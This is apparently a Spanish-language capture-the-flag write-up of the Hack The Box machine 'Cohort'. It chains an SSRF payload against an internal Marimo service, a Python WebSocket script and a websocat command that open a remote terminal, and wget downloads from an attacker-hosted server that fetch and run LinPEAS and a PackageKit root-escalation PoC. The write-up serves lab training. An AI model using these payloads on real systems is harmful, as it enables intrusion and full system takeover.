---
title: Cohort
slug: cohort
platform: Hack The Box
os: Linux
difficulty: Fácil
tags: [Web, Enumeración, SSRF, Marimo, PackageKit]
summary: De un SSRF al acceso a la terminal de Marimo y la escalada a root mediante PackageKit.
draft: false
status: resuelta
demo: false
cover: images/icon.webp
icon: images/icon.webp
---

## Reconocimiento

Empecé con una enumeración clásica: un escaneo rápido de todos los puertos TCP con Nmap y otro de los mil puertos más comunes para identificar servicios, versiones y ejecutar los scripts predeterminados.

```bash
nmap -p- -Pn -sS -T4 10.129.174.98 -oN escaneo_rapido.txt
nmap --top-ports 1000 -Pn -sCV 10.129.174.98 -oN escaneo_top_1000_ports.txt
```

![Escaneo de todos los puertos TCP con Nmap](./images/escaneo-todos-puertos.webp)

Aparecieron tres puertos abiertos: **22/SSH**, **80/HTTP** y **443/HTTPS**. El segundo escaneo identificó OpenSSH y nginx; además, el puerto 80 redirigía a `https://cohort.htb/` y el certificado mencionaba tanto ese dominio como `*.cohort.htb`.

![Identificación de servicios y certificado con Nmap](./images/escaneo-servicios.webp)

También hice una pasada con WhatWeb, aunque no reportó nada especialmente llamativo. Para poder acceder a la web por su nombre, añadí la dirección de la máquina a `/etc/hosts`:

```text
10.129.174.98 cohort.htb
```

![Entrada de cohort.htb en el archivo hosts](./images/hosts.webp)

Entré a curiosear la página y continué enumerando, pero las demás pruebas que hice en esta fase no revelaron nada relevante.

![Página principal de Cohort Analytics](./images/web-cohort.webp)

## Una posible puerta hacia el interior

Lo que sí me llamó la atención fue una funcionalidad que permitía registrar y validar una URL como fuente de datos, con formatos como CSV y JSON. Como el servidor tenía que consultar la dirección proporcionada, decidí probar un clásico: un **SSRF**, para comprobar si podía hacer que la aplicación accediera a sus propios servicios.

![Formulario para registrar y validar una fuente de datos](./images/panel-validacion.webp)

Intercepté la petición con Burp Suite y probé distintas maneras de referirme al localhost. Tanto `0.0.0.0` como `0` funcionaron; elegí esta última por pura comodidad: ¡menos caracteres que escribir!

![Petición de validación interceptada en Burp Suite](./images/peticion-validacion.webp)

Al enviar `https://0` en el campo `url`, la respuesta indicó `fetched_status: 200` y devolvió una vista previa del HTML de Cohort. Era una señal de que la aplicación estaba realizando la petición desde el servidor y nos daba una forma de seguir explorando desde allí.

![Respuesta de la validación al consultar https://0](./images/ssrf-ip-cero.webp)

## La pista de `/status`

Al principio pensé en probar puertos con Intruder de Burp Suite, pero la versión Community era bastante lenta. Investigando alternativas descubrí que algunas aplicaciones exponen información útil en una ruta `/status`, así que decidí consultarla mediante el SSRF:

```json
{"url":"https://0/status","format":"csv"}
```

La respuesta fue más interesante de lo que esperaba. Además de información sobre el servidor, describía dos servicios internos: una API en `127.0.0.1:5000` y un servicio llamado `notebooks` en `127.0.0.1:8888`. Para este último también revelaba el subdominio `nb-1be3782a8afd3ad5.cohort.htb` y una nota que lo describía como un espacio de trabajo interno para analistas.

![Respuesta de status con el subdominio y los puertos internos](./images/status-servicios-internos.webp)

Probé ambos puertos. El 5000 no me dio nada especialmente interesante, así que seguí con el 8888. Mi primer intento con `https://0:8888` devolvió un error SSL; al cambiar a HTTP, el servicio respondió.

![Error SSL al consultar el puerto 8888 mediante HTTPS](./images/error-ssl-puerto-8888.webp)

```json
{"url":"http://0:8888","format":"csv"}
```

La vista previa del HTML mostraba el título **marimo** y un formulario que solicitaba un token o contraseña. Ya tenía identificado el servicio que se escondía detrás del puerto interno.

![Respuesta del servicio Marimo en el puerto interno 8888](./images/marimo-puerto-8888.webp)

## Marimo y el acceso a la terminal

El título de la respuesta del puerto 8888 decía **marimo**. No conocía el servicio, así que lo busqué y después consulté su endpoint `/api/version` mediante el mismo SSRF:

```json
{"url":"http://0:8888/api/version","format":"csv"}
```

La respuesta mostró la versión `0.20.4`. Al investigar esa versión encontré la **CVE-2026-39987**, una vulnerabilidad que permitía ejecutar comandos a través del endpoint de terminal.

![Consulta de la versión de Marimo mediante SSRF](./images/version-marimo.webp)

Para llegar al servicio desde mi máquina utilicé el subdominio que había aparecido en `/status`. Marimo escuchaba internamente en el puerto 8888; nginx asociaba ese servicio al subdominio, que añadí a `/etc/hosts` para poder utilizarlo:

```text
10.129.174.98 nb-1be3782a8afd3ad5.cohort.htb
```

![Subdominio de notebooks añadido al archivo hosts](./images/hosts-subdominio.webp)

Trabajé con una prueba de concepto en Python y tuve que resolver un problema con la validación del certificado SSL. Durante el proceso intenté simplificarla y aproveché para entender mejor el código.

```python
import sys
import asyncio
import websockets
import ssl
from urllib.parse import urlparse

async def main():
    # 1. Comprobación de argumentos con len(sys.argv)
    if len(sys.argv) < 2:
        print(f"[!] Uso: python3 {sys.argv[0]} <url_objetivo>")
        print(f"[!] Ejemplo: python3 {sys.argv[0]} https://nb-1be3782a8afd3ad5.cohort.htb:8888")
        sys.exit(1)

    target_url = sys.argv[1]

    # 2. Desmenuzar la URL usando urlparse y extraer netloc
    parsed = urlparse(target_url)

    # Construir la URL del WebSocket de forma limpia (wss:// + netloc + path)
    ws_url = f"wss://{parsed.netloc}/terminal/ws"
    print(f"[*] Conectando al WebSocket: {ws_url}")

    # 3. Configurar SSL para omitir la validación de certificados autofirmados
    ssl_context = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ssl_context.check_hostname = False
    ssl_context.verify_mode = ssl.CERT_NONE

    try:
        # 4. Establecer la conexión asíncrona con el WebSocket
        async with websockets.connect(ws_url, ssl=ssl_context) as websocket:
            print("[+] ¡Conexión WebSocket establecida con éxito!")
            print("[*] Escribe tus comandos de Linux (escribe 'exit' para salir):\n")

            # 5. Bucle interactivo para enviar comandos y recibir respuestas
            while True:
                cmd = input("marimo-shell> ")
                if cmd.lower() in ["exit", "quit"]:
                    break
                if not cmd.strip():
                    continue

                # Enviar comando al servidor
                await websocket.send(cmd)

                # Recibir y mostrar la respuesta de la terminal
                response = await websocket.recv()
                print(response)

    except Exception as e:
        print(f"[-] Error en la conexión: {e}")

if __name__ == "__main__":
    # Ejecutar la función asíncrona principal
    asyncio.run(main())
```

Después descubrí que también podía conectarme directamente al mismo endpoint con `websocat`. La opción `--insecure` permitió establecer la conexión sin validar el certificado:

```bash
websocat --insecure wss://nb-1be3782a8afd3ad5.cohort.htb/terminal/ws
```

La conexión abrió una terminal como el usuario `marimo`.

![Acceso a la terminal de Marimo mediante websocat](./images/websocat-terminal.webp)

## Flag de usuario y enumeración local

Con acceso como `marimo`, encontré la flag de usuario en su directorio personal.

![Archivo user.txt en el directorio del usuario marimo](./images/flag-usuario.webp)

El siguiente objetivo era encontrar una vía para escalar privilegios. Descargué LinPEAS en mi máquina y lo transferí a Cohort con `wget` desde un servidor HTTP local:

```bash
# En la máquina de atacante
wget https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh

# En Cohort
wget http://10.10.15.34:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

![Transferencia de LinPEAS a la máquina Cohort](./images/transferencia-linpeas.webp)

LinPEAS señaló varios posibles vectores relacionados con el kernel, pero también destacó uno que llamó mi atención: **Pack2TheRoot**, una posible escalada de privilegios en PackageKit identificada como **CVE-2026-41651**. La herramienta detectó la versión `1.2.8-2ubuntu1.2` y la señaló como vulnerable.

![LinPEAS identifica un posible vector de escalada en PackageKit](./images/linpeas-packagekit.webp)

## Escalada de privilegios con PackageKit

Para comprobar ese camino descargué la [PoC de CVE-2026-41651](https://raw.githubusercontent.com/ashrafzaryouh/CVE-2026-41651/refs/heads/main/CVE-2026-41651.py) y la transferí a la máquina de la misma forma:

```bash
wget http://10.10.15.34:8000/CVE-2026-41651.py
chmod +x CVE-2026-41651.py
python3 CVE-2026-41651.py
```

![Transferencia de la PoC de PackageKit a Cohort](./images/transferencia-poc-packagekit.webp)

La PoC informó de que había creado un Bash SUID de root y abrió una shell privilegiada. Desde allí accedí a `/root` y encontré `root.txt`, completando la máquina.

![Ejecución de la PoC y acceso al directorio de root](./images/acceso-root.webp)
